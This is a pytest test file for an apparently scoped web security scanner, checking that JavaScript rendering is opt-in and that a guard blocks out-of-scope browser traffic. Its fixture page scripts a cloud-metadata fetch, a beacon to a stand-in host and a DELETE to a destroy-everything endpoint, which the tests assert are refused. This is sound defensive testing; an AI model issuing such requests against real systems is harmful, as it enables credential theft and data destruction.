"""M1: JS rendering is opt-in (D1); when enabled without pinning, the caveat
is surfaced; every browser request goes through the guard."""

from __future__ import annotations

from pathlib import Path

import httpx
import pytest

from vera.contracts import JS_UNPINNED_CAVEAT, CoverageLedger, ReportHeader, ScopeManifest

from tests.conftest import RecordingTransport, fake_app, write_scope
from tests.test_probe_tools import make_toolbox

CHROMIUM = Path("/opt/pw-browsers/chromium")


def js_app(req: httpx.Request) -> httpx.Response:
    if req.url.path == "/":
        page = """<html><body><div id=app></div>
        <script>
          document.getElementById('app').innerHTML = '<a href="/js-only?token=1">dyn</a>';
          fetch('http://169.254.169.254/latest/meta-data/').catch(()=>{});
          fetch('https://evil.other.test/beacon').catch(()=>{});
          fetch('/api/delete-everything', {method: 'DELETE'}).catch(()=>{});
        </script></body></html>"""
        return httpx.Response(200, text=page, headers={"content-type": "text/html"})
    return fake_app(req)


def test_rendering_disabled_by_default(tmp_path, audit, clock):
    t = RecordingTransport(js_app)
    tb = make_toolbox(write_scope(tmp_path), audit, t, clock)
    tb.load_scope()
    assert tb.scope.js_rendering == "disabled"
    inv = tb.call("vera_mapper", "surface_enumerate", {"depth": 1})
    assert inv["rendered_js"] is False and not any(e["path"] == "/js-only" for e in inv["endpoints"])
    assert tb.coverage().js_rendering_caveat is None


def test_reserved_pinned_modes_refused_until_m3(tmp_path, audit, clock):
    from vera.scope import ScopeError

    for mode in ("enabled-pinned", "enabled-proxy-pinned"):
        tb = make_toolbox(write_scope(tmp_path, name=f"{mode}.json", js_rendering=mode), audit, RecordingTransport(js_app), clock)
        with pytest.raises(ScopeError) as ei:
            tb.load_scope()
        assert ei.value.code == "js_rendering_reserved"


def test_caveat_is_derived_and_cannot_be_suppressed():
    led = CoverageLedger(js_rendering="enabled-unpinned-caveat", js_rendering_caveat=None)
    assert led.js_rendering_caveat == JS_UNPINNED_CAVEAT
    hdr = ReportHeader(target="t", operator="o", vera_version="0", mode="interactive", run_id="r", manifest_sha256="a" * 64,
                       audit_records=1, audit_last_hash="b" * 64, js_rendering="enabled-unpinned-caveat")
    assert hdr.js_rendering_caveat == JS_UNPINNED_CAVEAT


def test_rendering_routes_all_browser_traffic_through_guard(tmp_path, audit, clock, monkeypatch):
    pytest.importorskip("playwright")
    if not CHROMIUM.exists():
        pytest.skip("no chromium available")
    monkeypatch.setenv("VERA_CHROMIUM_PATH", str(CHROMIUM))
    t = RecordingTransport(js_app)
    tb = make_toolbox(write_scope(tmp_path, js_rendering="enabled-unpinned-caveat"), audit, t, clock)
    tb.load_scope()
    inv = tb.call("vera_mapper", "surface_enumerate", {"depth": 1})
    assert inv["rendered_js"] is True
    assert inv["js_rendering"] == "enabled-unpinned-caveat" and inv["js_rendering_caveat"] == JS_UNPINNED_CAVEAT
    assert tb.coverage().js_rendering_caveat == JS_UNPINNED_CAVEAT
    assert any(e["path"] == "/js-only" for e in inv["endpoints"])
    # nothing but in-scope GET/HEAD reached the wire
    assert {c.url.host for c in t.calls} == {"app.test"}
    assert {c.method for c in t.calls} <= {"GET", "HEAD"}
    # metadata + beacon refused by the guard, DELETE refused per method allowlist — all audited
    ev = [(e["event"], str(e["payload"].get("target", ""))) for e in audit.events]
    assert ("method_refused", "http://app.test/api/delete-everything") in ev
    assert any(name == "out_of_scope" and "169.254.169.254" in tgt for name, tgt in ev)
    assert any(name == "out_of_scope" and "evil.other.test" in tgt for name, tgt in ev)
